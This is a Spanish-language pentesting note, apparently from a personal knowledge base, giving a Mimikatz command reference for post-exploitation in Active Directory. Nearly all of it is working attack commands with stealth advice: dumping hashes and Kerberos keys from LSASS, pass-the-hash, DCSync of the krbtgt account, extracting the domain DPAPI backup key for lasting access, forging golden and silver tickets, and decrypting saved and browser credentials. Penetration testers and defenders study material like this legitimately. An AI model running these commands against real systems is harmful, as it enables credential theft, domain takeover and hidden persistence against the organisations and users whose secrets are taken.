---
tags:
  - Active-Directory
  - Windows
  - Pentesting/Post-Explotacion
Descripción: "Comandos de Mimikatz que de verdad se usan: sekurlsa (ekeys/pth/tickets), lsadump (dcsync/backupkeys/sam), kerberos y dpapi"
Fecha de actualización: 2026-11-23
Nota previa: "[[00 - Mimikatz - qué es y su realidad en 2026]]"
Nota siguiente: ""
Area: "[[Mimikatz.base|Mimikatz]]"
---
---

Todo empieza por habilitar el privilegio de depuración; sin él, `sekurlsa` falla:

```powershell
privilege::debug
token::elevate          # sube a SYSTEM si eres admin local
```

# sekurlsa — secretos de la memoria de LSASS

```powershell
sekurlsa::logonpasswords        # NT hashes y (si no hay Credential Guard) plaintext de sesiones activas
sekurlsa::ekeys                 # claves Kerberos AES128/AES256 — el oro para overpass-the-hash sigiloso
sekurlsa::msv                   # solo los hashes NTLM (MSV1_0)
sekurlsa::tickets /export       # exporta los .kirbi de todas las sesiones
sekurlsa::pth /user:Administrator /domain:x.local /ntlm:<hash> /run:cmd.exe   # pass-the-hash
```

<mark style="background: #FF5582A6;">`sekurlsa::ekeys` es preferible a `logonpasswords`</mark>: las claves AES permiten pedir tickets como el usuario (`asktgt /aes256` de Rubeus) **sin el downgrade a RC4** del PtH clásico, mucho más vigilado. Y sigue funcionando con Credential Guard, que solo protege el plaintext.

# lsadump — del DC y de la SAM local

```powershell
lsadump::dcsync /user:x\krbtgt           # replica los secretos de krbtgt (necesita derechos de replicación) → [[31 - DCSync]]
lsadump::dcsync /user:x\Administrator /all
lsadump::sam                              # hashes locales de la SAM (admin local)
lsadump::secrets                          # LSA secrets: contraseñas de servicios, cuentas de equipo
lsadump::backupkeys /system:dc01 /export  # la clave de respaldo DPAPI del dominio → descifra cualquier masterkey
lsadump::trust /patch                     # claves de los trust (inter-realm) → forjar referral tickets
```

<mark style="background: #8000E1A6;">`lsadump::backupkeys` es persistencia de dominio silenciosa</mark>: una sola extracción (como DA) te deja descifrar los secretos DPAPI de **cualquier** usuario del dominio para siempre, sin volver a tocar el DC → [[45 - LAPS y DPAPI de dominio]].

# kerberos — forjado e inyección

```powershell
kerberos::golden /user:Administrator /domain:x.local /sid:<dom-SID> /krbtgt:<hashNT> /ptt   # golden ticket
kerberos::golden /user:svc /domain:x.local /sid:<SID> /target:SQL01 /service:MSSQLSvc /rc4:<hashSvc> /ptt   # silver
kerberos::ptt ticket.kirbi
kerberos::purge
```

Para sigilo, el golden/diamond modernos se hacen mejor con Rubeus (`diamond`); mimikatz forja de cero → revisa el etype y el lifetime ([[69 - Forjado de tickets y su detección]]).

# dpapi — descifrar lo que protege el usuario

```powershell
dpapi::masterkey /in:"%APPDATA%\...\Protect\<SID>\<GUID>" /rpc     # descifra una masterkey vía el DC (backup key)
dpapi::cred /in:"%APPDATA%\...\Credentials\<GUID>"                 # credencial guardada
dpapi::chrome /in:"...\Login Data"                                 # contraseñas/cookies de Chromium (pre-ABE)
```

> [!warning]+ Chrome App-Bound Encryption
> Desde Chrome 127 (2024), las cookies/contraseñas usan **App-Bound Encryption** (una capa extra ligada a SYSTEM) además de DPAPI: `dpapi::chrome` ya no basta contra perfiles recientes. Hace falta descifrar la clave ABE con contexto SYSTEM (herramientas específicas). Para el material pre-ABE y las credenciales del Credential Manager, DPAPI sigue siendo la vía.

> [!info]+ Fuentes
> [adsecurity.org — Mimikatz command reference](https://adsecurity.org/?page_id=1821), [gentilkiwi/mimikatz wiki](https://github.com/gentilkiwi/mimikatz/wiki), [pypykatz (parseo offline)](https://github.com/skelsec/pypykatz). Contexto y OPSEC en [[00 - Mimikatz - qué es y su realidad en 2026]] y [[70 - OPSEC de credential access]].
